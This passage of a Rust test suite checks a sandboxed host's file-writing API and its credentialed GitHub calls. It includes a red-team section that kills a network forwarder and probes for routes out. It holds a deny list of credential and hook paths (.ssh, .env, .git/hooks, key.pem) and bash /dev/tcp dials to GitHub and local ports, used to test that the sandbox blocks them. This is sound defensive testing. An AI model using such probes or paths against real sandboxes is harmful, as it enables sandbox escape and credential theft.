#[test]
fn a_symlink_that_appears_after_put_is_refused_by_a_replacing_commit() {
    let (_d, r) = root();
    std::fs::write(r.join("t"), b"orig").unwrap();
    std::fs::write(r.join("victim"), b"v").unwrap();
    let mut h = put_host(&r, &r);
    let f = put_all(&mut h, "t", &r, b"new", 10);
    std::fs::remove_file(r.join("t")).unwrap();
    std::os::unix::fs::symlink(r.join("victim"), r.join("t")).unwrap();
    assert_eq!(code(h.call("commit", json!({ "id": f["id"], "replace": true }))), "IsSymlink");
    assert_eq!(std::fs::read(r.join("victim")).unwrap(), b"v");
    assert!(leftovers(&r).is_empty());
    h.close();
}

#[test]
fn a_target_that_is_a_directory_is_refused() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("d")).unwrap();
    let mut h = put_host(&r, &r);
    assert_eq!(code(h.call("put", json!({ "path": "d", "cwd": r, "size": 1 }))), "IsDirectory");
    for bad in ["d/", "d/.", ".", "..", ""] {
        assert_eq!(code(h.call("put", json!({ "path": bad, "cwd": r, "size": 1 }))), "BadRequest", "{bad:?}");
    }
    h.close();
}

#[test]
fn protected_and_credential_names_are_refused_with_no_way_to_allow_them() {
    let (_d, r) = root();
    for d in [".git/hooks", ".ssh", ".vscode", ".config/git", ".config/other"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    let mut h = put_host(&r, &r);
    for p in [
        ".git/hooks/pre-commit",
        ".git/config",
        ".bashrc",
        ".ssh/x",
        ".vscode/settings.json",
        ".env",
        "key.pem",
        ".config/git/config",
    ] {
        assert_eq!(code(h.call("put", json!({ "path": p, "cwd": r, "size": 1 }))), "Protected", "{p}");
    }
    assert!(!r.join(".git/hooks/pre-commit").exists() && !r.join(".bashrc").exists());
    // Beside them is fine.
    h.ok("put", json!({ "path": ".git/HEAD", "cwd": r, "size": 1 }));
    h.ok("put", json!({ "path": ".config/other/f", "cwd": r, "size": 1 }));
    h.close();
}

#[test]
fn the_protected_names_of_a_directory_a_roots_git_file_points_at_are_refused() {
    let (_d, r) = root();
    for d in ["store/hooks", "store/modules/a", "store/refs", "tree"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    std::fs::write(r.join("tree/.git"), "gitdir: ../store\n").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r, r.join("tree")], "sandbox": false }));
    for p in ["store/config", "store/hooks/pre-commit", "store/commondir", "store/modules/a/config"] {
        assert_eq!(code(h.call("put", json!({ "path": p, "cwd": r, "size": 1 }))), "Protected", "{p}");
    }
    for p in ["store/HEAD", "store/refs/config", "tree/config"] {
        h.ok("put", json!({ "path": p, "cwd": r, "size": 1 }));
    }
    h.close();
}

#[test]
fn a_parent_swapped_for_a_symlink_after_put_still_writes_into_the_original_directory() {
    let (_d, r) = root();
    let (_o, other) = root();
    std::fs::create_dir(r.join("dir")).unwrap();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "dir/f.txt", "cwd": r, "size": 7 }));
    // The real parent moves away and a link to somewhere else takes its place, before any byte is written.
    std::fs::rename(r.join("dir"), r.join("dir-moved")).unwrap();
    std::os::unix::fs::symlink(&other, r.join("dir")).unwrap();
    for (off, c) in [(0, &b"pay"[..]), (3, b"load")] {
        h.ok("write", json!({ "id": f["id"], "offset": off, "bytes": b64(c) }));
    }
    let c = h.ok("commit", json!({ "id": f["id"] }));
    assert_eq!(c["sha256"], hex::encode(sha2::Sha256::digest(b"payload")));
    assert_eq!(std::fs::read(r.join("dir-moved/f.txt")).unwrap(), b"payload", "lands in the original directory");
    assert!(std::fs::read_dir(&other).unwrap().next().is_none(), "nothing in the link's target");
    assert!(leftovers(&r.join("dir-moved")).is_empty());
    h.close();
}

#[test]
fn a_parent_swapped_after_put_does_not_leak_a_temp_file_into_the_link_target_before_commit() {
    let (_d, r) = root();
    let (_o, other) = root();
    std::fs::create_dir(r.join("dir")).unwrap();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "dir/f", "cwd": r, "size": 2 }));
    std::fs::rename(r.join("dir"), r.join("moved")).unwrap();
    std::os::unix::fs::symlink(&other, r.join("dir")).unwrap();
    h.ok("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"ab") }));
    assert!(std::fs::read_dir(&other).unwrap().next().is_none());
    assert_eq!(leftovers(&r.join("moved")).len(), 1, "the temp file is in the original directory");
    h.ok("discard", json!({ "id": f["id"] }));
    assert!(leftovers(&r.join("moved")).is_empty());
    h.close();
}

#[test]
fn bad_offsets_oversized_chunks_and_oversized_puts_are_refused() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "f", "cwd": r, "size": 10 }));
    let id = f["id"].clone();
    h.ok("write", json!({ "id": id, "offset": 0, "bytes": b64(b"abcd") }));
    let (gap, repeat, past) = (
        h.call("write", json!({ "id": id, "offset": 6, "bytes": b64(b"x") })),
        h.call("write", json!({ "id": id, "offset": 0, "bytes": b64(b"x") })),
        h.call("write", json!({ "id": id, "offset": 4, "bytes": b64(b"1234567") })),
    );
    assert_eq!(
        (code(gap.clone()), code(repeat), code(past)),
        ("BadRequest".into(), "BadRequest".into(), "BadRequest".into())
    );
    assert!(gap.unwrap_err().1.contains('4'), "the message names the expected offset");
    assert_eq!(code(h.call("write", json!({ "id": id, "offset": 4, "bytes": "not an object" }))), "BadRequest");
    assert_eq!(code(h.call("write", json!({ "id": id, "offset": 4, "bytes": { "$bytes": "!!!" } }))), "BadRequest");
    // A chunk over 512 KiB, in a put big enough to hold it.
    let big = h.ok("put", json!({ "path": "big", "cwd": r, "size": 600 * 1024 }));
    let chunk = vec![7u8; 512 * 1024 + 1];
    assert_eq!(code(h.call("write", json!({ "id": big["id"], "offset": 0, "bytes": b64(&chunk) }))), "BadRequest");
    h.ok("write", json!({ "id": big["id"], "offset": 0, "bytes": b64(&chunk[..512 * 1024]) }));
    // The declared size.
    assert_eq!(code(h.call("put", json!({ "path": "huge", "cwd": r, "size": (64u64 << 20) + 1 }))), "TooLarge");
    h.ok("put", json!({ "path": "huge", "cwd": r, "size": 64u64 << 20 }));
    h.close();
}

#[test]
fn a_commit_short_of_the_size_is_refused_and_the_put_can_continue() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "f", "cwd": r, "size": 4 }));
    h.ok("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"ab") }));
    assert_eq!(code(h.call("commit", json!({ "id": f["id"] }))), "BadRequest");
    assert!(!r.join("f").exists());
    h.ok("write", json!({ "id": f["id"], "offset": 2, "bytes": b64(b"cd") }));
    h.ok("commit", json!({ "id": f["id"] }));
    assert_eq!(std::fs::read(r.join("f")).unwrap(), b"abcd");
    h.close();
}

#[test]
fn discard_leaves_no_temp_file_and_the_id_is_gone() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "f", "cwd": r, "size": 3 }));
    h.ok("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"abc") }));
    assert_eq!(leftovers(&r).len(), 1);
    h.ok("discard", json!({ "id": f["id"] }));
    assert!(leftovers(&r).is_empty());
    assert_eq!(code(h.call("write", json!({ "id": f["id"], "offset": 3, "bytes": b64(b"") }))), "UnknownId");
    assert!(!r.join("f").exists());
    h.close();
}

#[test]
fn reconfiguring_drops_a_put_and_its_temp_file() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "f", "cwd": r, "size": 1 }));
    h.ok("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"a") }));
    h.ok("configure", json!({ "roots": [r] }));
    assert!(leftovers(&r).is_empty());
    assert_eq!(code(h.call("commit", json!({ "id": f["id"] }))), "UnknownId");
    h.close();
}

#[test]
fn the_end_of_the_connection_deletes_the_temp_file() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "f", "cwd": r, "size": 3 }));
    h.ok("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"ab") }));
    assert_eq!(leftovers(&r).len(), 1);
    h.close();
    assert!(leftovers(&r).is_empty());
    assert!(!r.join("f").exists());
}

#[test]
fn a_tilde_path_expands_and_the_facts_say_so() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("inbox")).unwrap();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "~/inbox/x", "size": 1 }));
    let to = format!("{}/inbox/x", r.display());
    assert_eq!(f["tilde"], json!([{ "index": "path", "from": "~/inbox/x", "to": to }]));
    assert_eq!(f["rel"], "inbox/x");
    h.close();
}

#[test]
fn a_put_id_of_another_connection_is_unknown() {
    let (_d, r) = root();
    let mut a = put_host(&r, &r);
    let mut b = put_host(&r, &r);
    let f = a.ok("put", json!({ "path": "f", "cwd": r, "size": 1 }));
    assert_eq!(code(b.call("write", json!({ "id": f["id"], "offset": 0, "bytes": b64(b"a") }))), "UnknownId");
    assert_eq!(code(b.call("commit", json!({ "id": f["id"] }))), "UnknownId");
    assert_eq!(code(b.call("discard", json!({ "id": f["id"] }))), "UnknownId");
    a.close();
    b.close();
}

#[test]
fn put_ids_do_not_collide_with_spawn_ids() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let p = h.ok("put", json!({ "path": "f", "cwd": r, "size": 1 }));
    let s = h.ok("spawn", json!({ "argv": ["echo", "x"], "cwd": r }));
    assert_ne!(p["id"], s["id"]);
    assert!(p["id"].as_str().unwrap().starts_with('p') && s["id"].as_str().unwrap().starts_with('c'));
    assert_eq!(code(h.call("start", json!({ "id": p["id"] }))), "UnknownId", "a put is not a call");
    h.close();
}

// --- a credentialed call: the host injects the provider's token (src/credential.rs) ---

/// The sha256 of the pinned gh manifest, the hash a worker names in `credential.manifest`.
fn gh_manifest_hash() -> String {
    let p = Path::new(env!("CARGO_MANIFEST_DIR")).join("vectors/program-manifests/manifests/gh.json");
    sha256_hex(&std::fs::read(p).unwrap())
}

/// A directory holding a fake `name` (a bash script): it prints `tok_fake` for gh's token arguments and runs `body`
/// otherwise. Put first on the session's PATH, it is what the call's `gh` resolves to.
fn fake_program(name: &str, body: &str) -> (tempfile::TempDir, PathBuf) {
    use std::os::unix::fs::PermissionsExt;
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().canonicalize().unwrap();
    let p = dir.join(name);
    let script = format!(
        "#!/bin/bash\nif [ \"$*\" = \"auth token --hostname github.com\" ]; then echo tok_fake; exit 0; fi\n{body}\n"
    );
    std::fs::write(&p, script).unwrap();
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    (d, dir)
}

fn configure_with(h: &mut Host, r: &Path, bin: &Path, sandbox: bool) {
    h.ok("configure", json!({ "roots": [r], "sandbox": sandbox, "path": [bin, "/usr/bin", "/bin"] }));
}

/// Whether this host offers the github credential: macOS, or bubblewrap with Landlock.
fn holds_credentials(h: &mut Host) -> bool {
    h.ok("hello", json!({}))["credentials"] == json!(["github"])
}

#[test]
fn hello_offers_the_github_credential_only_where_the_sandbox_holds_it() {
    let mut h = Host::start();
    let v = h.ok("hello", json!({}));
    let sandbox = v["sandbox"]["available"] == json!(true);
    if cfg!(target_os = "macos") || (sandbox && v["sandbox"]["landlockAbi"].is_i64()) {
        assert_eq!(v["credentials"], json!(["github"]), "{v}");
    } else {
        assert_eq!(v["credentials"], json!([]), "bubblewrap without Landlock holds no credentialed profile: {v}");
    }
    h.close();
}

#[test]
fn a_credentialed_gh_reaches_only_its_proxy_and_the_proxy_only_the_listed_hosts() {
    let (_d, r) = root();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let port = listener.local_addr().unwrap().port();
    // By address: bash 3.2's /dev/tcp does not resolve github.com on macOS even unconfined. A failed `exec` redirect
    // ends a non-interactive bash, so each probe runs in its own subshell.
    use std::net::ToSocketAddrs;
    // CI (WMLHOST_REQUIRE_SANDBOX) has the network, so there a skip is a failure, not a silent pass.
    let required = std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() == Ok("1");
    let Some(ip) = ("github.com", 443).to_socket_addrs().ok().and_then(|mut a| a.find(|a| a.is_ipv4())) else {
        assert!(!required, "github.com does not resolve on CI; the credentialed profile's network went unchecked");
        eprintln!("github.com does not resolve here; the credentialed profile's network is not checked");
        return;
    };
    let ip = ip.ip();
    // Through the proxy (the one address the profile allows), a listed and an unlisted name; then around it.
    let body = format!(
        "echo \"token=$GH_TOKEN config=$GH_CONFIG_DIR tmp=$TMPDIR prompt=$GH_PROMPT_DISABLED proxy=$HTTPS_PROXY no=[$NO_PROXY]\"\n\
         P=${{HTTPS_PROXY##*:}}\n\
         for h in github.com example.com; do (exec 5<>/dev/tcp/127.0.0.1/$P; printf 'CONNECT %s:443 HTTP/1.1\\r\\n\\r\\n' $h >&5; \
           read -r l <&5; echo \"via-proxy $h: $l\"); done\n\
         (exec 3<>/dev/tcp/{ip}/443) && echo reached-443\n\
         (exec 4<>/dev/tcp/127.0.0.1/{port}) && echo reached-local"
    );
    let (_b, bin) = fake_program("gh", &body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    if !holds_credentials(&mut h) {
        configure_with(&mut h, &r, &bin, true);
        let e = h.call("spawn", json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred })).unwrap_err();
        assert_eq!(
            e.0, "SandboxFailed",
            "without Landlock the credentialed profile is refused, never run ordinary: {e:?}"
        );
        return h.close();
    }
    // Control: unsandboxed, github.com:443 is reachable from here, so the sandboxed result below means something.
    configure_with(&mut h, &r, &bin, false);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    if !text(&h.read_all(&d["stdout"])).contains("reached-443") {
        assert!(!required, "github.com:443 is unreachable on CI; the credentialed profile's network went unchecked");
        eprintln!("github.com:443 is unreachable from this machine; the credentialed profile's network is not checked");
        return h.close();
    }
    let _ = listener.accept();
    configure_with(&mut h, &r, &bin, true);
    // The ordinary profile reaches nothing.
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    assert!(!text(&h.read_all(&d["stdout"])).contains("reached-443"), "the ordinary profile reached the network");
    let (f, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let hosts = json!([
        "api.github.com",
        "github.com",
        "uploads.github.com",
        "codeload.github.com",
        "raw.githubusercontent.com",
        "release-assets.githubusercontent.com"
    ]);
    assert_eq!(
        f["credential"],
        json!({ "provider": "github", "ports": [443], "hosts": hosts, "profile": "credentialed:github",
                "scopeEnforced": false })
    );
    assert_eq!(f["placement"], "host-sandbox");
    let out = text(&h.read_all(&d["stdout"]));
    assert!(out.contains("token=tok_fake "), "the provider's token is in the call's env: {out}");
    assert!(out.contains("prompt=1"), "{out}");
    let tmp = out.split("tmp=").nth(1).unwrap().split(' ').next().unwrap();
    assert!(out.contains(&format!("config={tmp}/github ")), "a throwaway config dir under the call's tmp: {out}");
    assert!(out.contains("no=[]"), "no host is exempt from the proxy: {out}");
    assert!(out.contains("via-proxy github.com: HTTP/1.1 200"), "a listed host is reached through the proxy: {out}");
    assert!(out.contains("via-proxy example.com: HTTP/1.1 403"), "an unlisted host is refused by the proxy: {out}");
    assert!(!out.contains("reached-443"), "the credentialed profile reached github.com:443 around its proxy: {out}");
    assert!(!out.contains("reached-local"), "a local port other than the proxy's was reached: {out}");
    std::thread::sleep(Duration::from_millis(100));
    assert!(listener.accept().is_err(), "a credentialed call reached a port other than its proxy's");
    assert_eq!(
        d["envelope"],
        json!({ "write": "today", "exec": "program-only", "profile": "credentialed:github", "hosts": hosts })
    );
    // The proxy closed with the call. On Linux the call's port is its forwarder's, in a namespace that ended with it;
    // the host's end is a unix socket, removed with the proxy (src/proxy.rs, unit-tested there).
    let proxy_port: u16 =
        out.split("proxy=http://127.0.0.1:").nth(1).unwrap().split(' ').next().unwrap().parse().unwrap();
    if cfg!(target_os = "linux") {
        assert_eq!(proxy_port, 18443, "a Linux call reaches its proxy through the forwarder's fixed port: {out}");
    } else {
        assert!(std::net::TcpStream::connect(("127.0.0.1", proxy_port)).is_err(), "the call's proxy outlived it");
    }
    assert!(!Path::new(tmp).exists(), "the call's tmp, config dir included, is gone after the call");
    h.close();
}

// --- red team: the Linux edges of a credentialed call (PR 2b, session window-ml-redteam-e3, rule 10) ---
//
// On Linux the host's proxy is a unix socket under the session's `sock/`, one private directory per call, and the
// sandbox hides `sock/` while binding back only the call's own directory; the call reaches it through a forwarder in
// its own empty network namespace. The rows above pin what the call may reach THROUGH that route. These pin the route
// itself: the other sockets in the same session are not in the call's view, and the forwarder is the only way out.
// Each was re-run against a weakened guard (noted beside it) so neither can pass with the guard gone.

/// The session directory the host made for its run: `wmlhost-<pid>-<hex>` under the system temp dir, as `Store::create`
/// makes it. One host, one session; more than one means the row would read a stranger's sockets.
fn session_store(h: &Host) -> PathBuf {
    let pre = format!("wmlhost-{}-", h.child.id());
    let mut found: Vec<PathBuf> = std::fs::read_dir(std::env::temp_dir())
        .unwrap()
        .filter_map(|e| e.ok())
        .map(|e| e.path())
        .filter(|p| p.file_name().and_then(|n| n.to_str()).is_some_and(|n| n.starts_with(&pre)))
        .collect();
    assert_eq!(found.len(), 1, "exactly one session directory for this host: {found:?}");
    found.pop().unwrap()
}

/// Every host pid whose argv carries `needle` as one whole argument, read from the TEST's own `/proc`: a call's
/// ruleset may deny it that view, and its pid namespace may not hold the process at all, so the row finds the
/// forwarder from here. An exact argument match, so only this call's forwarder can match.
fn pids_naming(needle: &Path) -> Vec<u32> {
    let want = needle.as_os_str().as_encoded_bytes();
    let Ok(dir) = std::fs::read_dir("/proc") else { return vec![] };
    dir.filter_map(|e| e.ok())
        .filter_map(|e| Some((e.file_name().to_str()?.parse::<u32>().ok()?, e.path())))
        .filter(|(_, p)| std::fs::read(p.join("cmdline")).is_ok_and(|raw| raw.split(|b| *b == 0).any(|a| a == want)))
        .map(|(pid, _)| pid)
        .collect()
}

/// SIGKILLs `pid` from the test's side, as `src/runner.rs` kills a call's tree.
fn kill_pid(pid: u32) -> bool {
    use rustix::process::{Pid, Signal};
    i32::try_from(pid)
        .ok()
        .and_then(Pid::from_raw)
        .is_some_and(|p| rustix::process::kill_process(p, Signal::KILL).is_ok())
}

/// Whether every thread of `pid` has ended: gone, or a zombie with no other thread left, so a row waiting on this waits
/// for the work to have ended, not for a signal to have been sent. A process whose first thread has ended reads as a
/// zombie while others still run, and its files and sockets are open until the last one ends. Both figures come from
/// one read: a list of `/proc/<pid>/task` can miss a thread that ends beside another.
fn finished(pid: u32) -> bool {
    let Ok(stat) = std::fs::read_to_string(format!("/proc/{pid}/stat")) else { return true };
    // The command name may hold spaces and parentheses: the fields start after the LAST `)`, with the state (field 3).
    let fields: Vec<&str> =
        stat.rsplit_once(')').map(|(_, rest)| rest.split_whitespace().collect()).unwrap_or_default();
    let ended = fields.first().is_some_and(|state| *state == "Z" || *state == "X");
    let threads = fields.get(17).and_then(|n| n.parse::<u32>().ok());
    ended && threads.is_some_and(|n| n <= 1)
}

#[test]
fn another_calls_proxy_socket_is_not_in_a_linux_calls_view_and_its_own_is() {
    // The session's `sock/` is masked (a tmpfs) and only the call's own directory is bound back after the masks
    // (src/sandbox.rs `bwrap_args`), so a call cannot borrow another call's proxy — a second route to the same hosts,
    // held by a call whose own grant may be older or wider. A credentialed call's socket is bound at START, not spawn
    // (src/session.rs reads the token and starts the proxy there), and it is unlinked when that call ends, so the other
    // call is STARTED and held open (its body spins until the test writes `finish`) while this row's call runs: the mask
    // is measured against a socket that really exists outside it. Measured against the real mount: the body names its
    // own socket from its TMPDIR and takes the other call's path from a file the test wrote, so nothing is guessed.
    // Weakened guard it was re-run against: `sock/` dropped from `plan.hidden` (src/session.rs), which lists the other
    // call's directory and reds the exact-set assertion.
    if !cfg!(target_os = "linux") {
        return;
    }
    let (_d, r) = root();
    let body = "if [ \"$2\" = /hold ]; then while [ ! -e ./finish ]; do :; done; exit 0; fi\n\
                STORE=${TMPDIR%/tmp/*}\n\
                ID=${TMPDIR##*/}\n\
                S=$STORE/sock\n\
                OWN=$S/$ID/p.sock\n\
                FOREIGN=\"\"\n\
                read -r FOREIGN < ./foreign-file 2>/dev/null\n\
                echo \"own=$OWN\"\n\
                if [ -S \"$OWN\" ]; then echo own=socket; else echo own=absent; fi\n\
                for d in \"$S\"/*; do echo \"seen=$d\"; done\n\
                if [ -e \"$FOREIGN\" ]; then echo foreign=present; else echo foreign=absent; fi\n\
                if [ -e \"${FOREIGN%/*}\" ]; then echo foreign-dir=present; else echo foreign-dir=absent; fi";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    if !holds_credentials(&mut h) {
        eprintln!(
            "this Linux sandbox has no Landlock, so a credentialed call cannot run; the socket mask is not checked"
        );
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    // Another call in the same session, STARTED and held open (its body spins until `finish`), so its socket is bound
    // and not yet unlinked while this row's call runs.
    let other = h.ok(
        "spawn",
        json!({ "argv": ["gh", "api", "/hold"], "cwd": r, "timeoutMs": 60_000, "credential": cred.clone() }),
    )["id"]
        .as_str()
        .unwrap()
        .to_string();
    h.ok("start", json!({ "id": other }));
    let store = session_store(&h);
    let sock = store.join("sock");
    let foreign = sock.join(&other).join("p.sock");
    for _ in 0..250 {
        if foreign.exists() {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    assert!(foreign.exists(), "control: the other call's socket was bound at start: {}", foreign.display());
    // The path the call is told to look for, in a file in its root; the call itself is spawned after it is written.
    std::fs::write(r.join("foreign-file"), foreign.to_string_lossy().as_bytes()).unwrap();
    let id =
        h.ok("spawn", json!({ "argv": ["gh", "api", "/z"], "cwd": r, "timeoutMs": 60_000, "credential": cred }))["id"]
            .as_str()
            .unwrap()
            .to_string();
    h.ok("start", json!({ "id": id }));
    let d = h.done(&id);
    let out = text(&h.read_all(&d["stdout"]));
    let mine: PathBuf = out.lines().find_map(|l| l.strip_prefix("own=")).map(PathBuf::from).unwrap_or_default();
    assert_eq!(mine, sock.join(&id).join("p.sock"), "the body's own socket is where the host put this call's: {out}");
    let seen: Vec<&str> = out.lines().filter(|l| l.starts_with("seen=")).collect();
    assert_eq!(
        seen,
        vec![format!("seen={}", sock.join(&id).display())],
        "the call's socket directory holds exactly its own: {out}"
    );
    assert!(out.contains("own=socket"), "control: the call's own socket is bound back and reads as a socket: {out}");
    assert!(out.contains("foreign=absent"), "another call's socket was in a Linux call's view: {out}");
    assert!(out.contains("foreign-dir=absent"), "another call's socket DIRECTORY was in a Linux call's view: {out}");
    // Release the held call: the spin ends with the file, and cancel ends the call either way.
    std::fs::write(r.join("finish"), b"").unwrap();
    let _ = h.call("cancel", json!({ "id": other }));
    h.close();
}

#[test]
fn killing_a_linux_calls_forwarder_leaves_no_route_out() {
    // The forwarder is started before the call's ruleset applies (src/exec_under.rs) and is killed here from the
    // TEST's side, by host pid, found as the `wmlhost forward` process whose argv names this call's socket path: the
    // call's own view is not something this row may rely on (on the ubuntu job its ruleset denied it `/proc`, and its
    // pid namespace showed no live pid above its own). What the call must not gain from the forwarder's death is a
    // route: the network namespace is empty (`--unshare-net`), and the only address in it was the forwarder's port.
    // Measured around the kill, the listed name through the proxy and GitHub by address.
    // Weakened guard it was re-run against: `--unshare-net` dropped from `bwrap_fixed_args`, after which the direct
    // dial reaches 443 and reds the last assertion.
    if !cfg!(target_os = "linux") {
        return;
    }
    use std::net::ToSocketAddrs;
    let (_d, r) = root();
    let required = std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() == Ok("1");
    let Some(ip) = ("github.com", 443).to_socket_addrs().ok().and_then(|mut a| a.find(|a| a.is_ipv4())) else {
        assert!(
            !required,
            "github.com does not resolve on CI; the call's route out after its forwarder died went unchecked"
        );
        eprintln!("github.com does not resolve here; the forwarder's death is not checked");
        return;
    };
    let ip = ip.ip();
    // Two phases, so the kill lands between them: the first dial goes through the forwarder, the call then says
    // `dialed` and waits for `kill-it` (which the test writes only once the forwarder's process has ENDED, not merely
    // been signalled), and the second pair of dials runs after it.
    let body = format!(
        "P=${{HTTPS_PROXY##*:}}\n\
         (exec 5<>/dev/tcp/127.0.0.1/$P; printf 'CONNECT github.com:443 HTTP/1.1\\r\\n\\r\\n' >&5; read -r l <&5; echo \"before=$l\") 2>&1\n\
         : > ./dialed\n\
         while [ ! -e ./kill-it ]; do :; done\n\
         (exec 6<>/dev/tcp/127.0.0.1/$P) 2>&1; echo \"after-local-rc=$?\"\n\
         (exec 7<>/dev/tcp/{ip}/443) 2>&1; echo \"after-direct-rc=$?\""
    );
    let (_b, bin) = fake_program("gh", &body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    if !holds_credentials(&mut h) {
        eprintln!(
            "this Linux sandbox has no Landlock, so a credentialed call cannot run; the route out is not checked"
        );
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let id =
        h.ok("spawn", json!({ "argv": ["gh", "api", "/x"], "cwd": r, "timeoutMs": 60_000, "credential": cred }))["id"]
            .as_str()
            .unwrap()
            .to_string();
    h.ok("start", json!({ "id": id }));
    let dialed = r.join("dialed");
    for _ in 0..500 {
        if dialed.exists() {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    assert!(dialed.exists(), "control: the call reached its first dial and asked for the kill");
    // The forwarder, exactly: the process whose argv carries THIS call's socket path.
    let sock = session_store(&h).join("sock").join(&id).join("p.sock");
    let fwd = pids_naming(&sock);
    assert_eq!(fwd.len(), 1, "control: one forwarder serves this call's socket, {}: {fwd:?}", sock.display());
    assert!(kill_pid(fwd[0]), "the row could not signal the forwarder ({}), so it did not run", fwd[0]);
    // A signal that has been sent is not a process that has ended: its listening socket closes when it does, so the
    // call is released only after that, or the second dial races the teardown and answers from a forwarder still alive.
    for _ in 0..250 {
        if finished(fwd[0]) {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    assert!(finished(fwd[0]), "control: the forwarder ({}) had ended before the call dialled again", fwd[0]);
    std::fs::write(r.join("kill-it"), b"").unwrap();
    let d = h.done(&id);
    let out = text(&h.read_all(&d["stdout"]));
    assert!(
        out.contains("before=HTTP/1.1 200"),
        "control: the listed host was answered through the forwarder before it died: {out}"
    );
    assert!(!out.contains("after-local-rc=0"), "the forwarder's port still answered after its death: {out}");
    assert!(!out.contains("after-direct-rc=0"), "with the forwarder dead the call reached GitHub by address: {out}");
    // Both negative assertions above are vacuous unless the second phase ran: a call that died between `dialed` and
    // `kill-it` leaves stdout at `before=…`, with neither `after-*` line to fail.
    for k in ["after-local-rc=", "after-direct-rc="] {
        assert!(
            out.lines().any(|l| l.starts_with(k)),
            "the second phase ran, so the two negatives are not vacuous: {out}"
        );
    }
    h.close();
}

#[test]
fn a_program_a_credentialed_call_runs_opens_dev_null() {
    let (_d, r) = root();
    // git opens /dev/null for reading and writing before it does anything else.
    let (_b, bin) = fake_program("gh", "git --version");
    let mut h = Host::start();
    if !holds_envelopes(&mut h) {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(out.starts_with("git version "), "{out}{}", err_of(&mut h, &d));
    h.close();
}

#[test]
fn no_token_is_secret_unavailable_and_the_program_never_runs() {
    use std::os::unix::fs::PermissionsExt;
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", "");
    let marker = r.join("ran");
    // logged out: the token arguments fail, anything else leaves a marker
    std::fs::write(bin.join("gh"), format!("#!/bin/bash\n[ \"$1\" = auth ] && exit 1\necho > {}\n", marker.display()))
        .unwrap();
    std::fs::set_permissions(bin.join("gh"), std::fs::Permissions::from_mode(0o755)).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() || !holds_credentials(&mut h) {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let f = h.ok("spawn", json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let e = h.call("start", json!({ "id": f["id"] })).unwrap_err();
    assert_eq!(e.0, "SecretUnavailable", "{e:?}");
    assert!(!marker.exists(), "the call ran without its token");
    h.close();
}

#[test]
fn a_credential_is_refused_for_another_program_an_unpinned_manifest_a_bad_shape_or_no_sandbox() {
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", "true");
    let (_c, curl_bin) = fake_program("curl", "true");
    let mut h = Host::start();
    configure_with(&mut h, &r, &bin, true);
    let code = |h: &mut Host, argv: Value, cred: Value| {
        h.call("spawn", json!({ "argv": argv, "cwd": r, "credential": cred })).map(|_| ()).unwrap_err().0
    };
    let hash = gh_manifest_hash();
    assert_eq!(code(&mut h, json!(["gh"]), json!({ "provider": "aws", "manifest": hash })), "CredentialRefused");
    let zeros = "0".repeat(64);
    assert_eq!(code(&mut h, json!(["gh"]), json!({ "provider": "github", "manifest": zeros })), "CredentialRefused");
    for bad in [
        json!("github"),
        json!({ "provider": "github" }),
        json!({ "provider": "github", "manifest": hash, "env": "X" }),
    ] {
        assert_eq!(code(&mut h, json!(["gh"]), bad.clone()), "BadRequest", "{bad}");
    }
    let curl = curl_bin.join("curl");
    let refused = code(&mut h, json!([curl]), json!({ "provider": "github", "manifest": hash }));
